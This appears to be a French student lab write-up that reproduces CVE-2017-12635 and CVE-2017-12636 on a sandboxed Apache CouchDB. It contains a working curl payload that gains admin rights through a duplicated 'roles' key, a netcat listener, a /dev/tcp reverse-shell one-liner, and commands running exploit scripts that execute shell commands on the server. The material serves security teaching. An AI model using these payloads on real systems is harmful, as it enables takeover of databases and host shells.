# ****Welcome to the Etude_Faille_CVE_12635_12636 wiki!****

Etude de cas dans le cadre du certificat SEOC 2020/2021 

****PoC de CVE-2017-12635 (Apache CouchDB 1.7.0 / 2.x <2.1.1) - Escalade de privilèges à distance****
réalisé par: 
- julien.roussely@sfr.fr 
- couliou.yannick@gmail.com 
- julien.raoux64@sfr.fr
- guillaume.clavel@laposte.net

## Etape 0 : Mise en place de l'environnement de travail
### Mise en place d'un environnement de travail sécurisé via une box Vagrant
 `viardots /ensmagsecu` sur PC Ensimag via connection SSH
### Téléchargement du depot GITHUB depuis la machine virtuelle
   https://github.com/Guillaumeclavel/Etude_Faille_CVE_12636  
   ![Telechargement](./images/Capture1_telechargement.PNG)
   /!\ Mise en place d'un dépot public pour faciliter l'accès  
### Extraction et positionnement dans le répertoire de travail  
Extraction de l'archive dans le repertoire Home
![Extract](./images/Capture2_Extract.PNG) 
## Etape 1) Lancement du docker serveur "couchdb"
### Via le docker-compose
Avec la ligne de commande de suivante`docker-compose up`  
![DockerCompose](./images/Capture3_Docker_compose_lancement.PNG)
### En ligne de commande
Ici version 1.6.1, toujours sur le port 5984
`docker container run -d --name couchdb-sandbox -p 5984:5984 couchdb:1.6.1`
### Vérification de la création du serveur
- Statut du container  [Status_Docker](./images/Status_Docker.PNG)
- Ou, en ligne de commande via CURL
`curl -X GET http://localhost:5984`  
   Tuto Curl disponible ici -> https://curl.se/docs/httpscripting.html  
- Ou via l'interface "Futon"
    `http://127.0.0.1:5984/_utils/`
    >> Futon permet d’exploiter toutes les fonctionnalités de CouchDB et rend aisée l’utilisation des fonctionnalités avancées.
    À l’aide de Futon, nous pouvons créer et détruire des bases de données, consulter et éditer des documents, créer et parcourir les vues MapReduce et déclencher la réplication entre les bases de données.
    Pour accéder à Futon depuis votre navigateur web, allez sur :
    
    ![Futon](./images/Capture4_Couch_DB_Verification_BonFonctionnement.PNG)

## Etape 2 : Escalade de Privilege {Mise en en évidence de la faille 12635}
### Vérification des base de données créée:
`curl -X GET http://localhost:5984/_all_dbs`
### Création d'une nouvelle base:
`curl -X PUT http://localhost:5984/records`
### Création du compte admin: 
`curl -X PUT http://localhost:5984/_config/admins/admin -d '"admin"'`  
>> log : admin, mdp : admin

### Creation d'une base:
- Sans l'identification ADMIN :
    `curl -X PUT http://localhost:5984/new_records`
    >> Pas bon car par le bon compte utilisateur.
- Avec l'identification ADMIN :
    `curl -X PUT http://admin:admin@localhost:5984/new_records`
    >> Fonctionnelle car utilisation du compte admin.

### Démonstration que l'on peut créer une nouvelle base, sans les droits "Admin"
- Exploitation de la faille 12635 
    Ajout d'un utilisateur, sans droit admin particulier ==> "roles" déclaré 2 fois 
    `curl -X PUT http://localhost:5984/_users/org.couchdb.user:guest \  
        -H "Accept: application/json" \  
        -H "Content-Type: application/json" \  
        -d '{"name": "guest", "password": "guest", "roles": ["_admin"], "roles": [], "type": "user"}'`  
- Tentative de suppression de la base de données créée précédement, sans identifiant : 
    `curl -X DELETE http://localhost:5984/new_records`
    >> Ne fonctionne pas car pas de droit.
- Tentative de suppression de la base de données, sous identification  'guest'
    `curl -X DELETE http://guest:guest@localhost:5984/new_records`  
    >> On peut alors supprimer la base de donnée, le compte "guest" a obtenu le "rôle" admin, sans que le role guest n'est été créé par l'admin
    (Escalade de privilege)
## Etape 3 : A partir de ce nouveau privilège, exploitation de la faille 12636
L'objectif de la faille est de montrer que l'on peut lancer des commandes "shell", à partir du serveur.
Pour exploiter cette faille, on va de la mettre en évidence suivant 3 pistes: 
1) "command Curl"
2) " script python command simple "ip" or "ifconfig"
1) "script python shell reverse"

###)En ligne de commande Curl  
-   Mise en place d'un ****Port**** pour l'écoute  
    A partir d'une fenetre de commande, on lance la commande suivante:   
    `nc -lvvp 1420`  
    ![ecoute](./images/Capture6_EcoutePort1420.PNG)
-    Analyse des ports utilisés sur la VM    
    Avec la commande : `sudo netstat -tunlp`  
    ![SocketAnalyse](./images/Capture5_Analyse_Port_Communication.PNG)
        >> On observe que le programme Python ecoute le port 6080
        >> L'adresse locale 0.0.0.0:1420 est bien sur écoute protocole tcp et tcp6
        >> le docker-proxy ecoute sur le port 5984
-    En ligne de commande CURL  
    ![Command_Curl](./images/CaptureEcran_Command_Curl.PNG)
    On cherche à détourner une fonctionnalité de Couchdb, qui autorise la définition de son propre language pour l'appel des fonction "Map/reduce".
    L'idée est de détourner cette fonctionnalité en déclarant des taches "shell", executé lors de l'appel de ces fonctions.
    
    (javascript, coffeescript, cmd ==> Commande shell)
    ![Language_declaré](./images/Declaration_language_BDD.PNG)
Envoyer via une commande shell l'information "ifconfig" sur l'adresse ip/port précisé
--> On remarque que le commande, n'est pas comprise 
###) Command sur la base script PYTHON
Sur des fonctions simple IP par exemple
On se place dans le repertoire suivant et on lance `code .` 
![LancementPython](./images/Capture7_Python.PNG)

on lance un terminal depuis code
![TerminalPython](./images/Capture7_Python_terminal.PNG)  
L'objectif est de démontrer que l'on peut introduire des commandes shell
la commande ici lancée est la suivante : `python3 Exploit_12636.py --priv -c "ip" http:\\localhost:5984`  
![TerminalPython](./images/Capture8_Result_Python.PNG)
>> On voit que dans la fenetre de commande couchDB, la commande ip est excecuté, heureusement n'est pas transmis à l'IP attaquant
'
###) Command sur la base script PYTHON : reverse shell
Le principe du reserve shell est que l'assaillant est accès directement à une interface shell depuis son poste :

La commande shell suivante sur la machine host : `sh -i >& /dev/tcp/0.0.0.0/1420 0>&1`, 
ouvre un accès shell, avec des commandes déclarées depuis l'adresse IP /port déclaré (ici 0.0.0.0/1420), mais executé sur la machine host.
Un assaillant ayant introduit cette commande sur un serveur, et écoutant l'adresse déclaré pourra lancer depuis son poste, tout type de comamnde. 
Exmple mis en place sur la VM : 
![Reserve shell](./images/Capture7_Python.PNG)
On lance la commande suivante depuis terminal "Code", ayant au préalable ouvert une fenetre commande écoutant le port 1420
`python3 exp.py http://localhost:5984 1.6 127.0.0.1 1420`
![Reserve shell](./images/Test_function.PNG)

Sur des fonctions simple IP par exemple
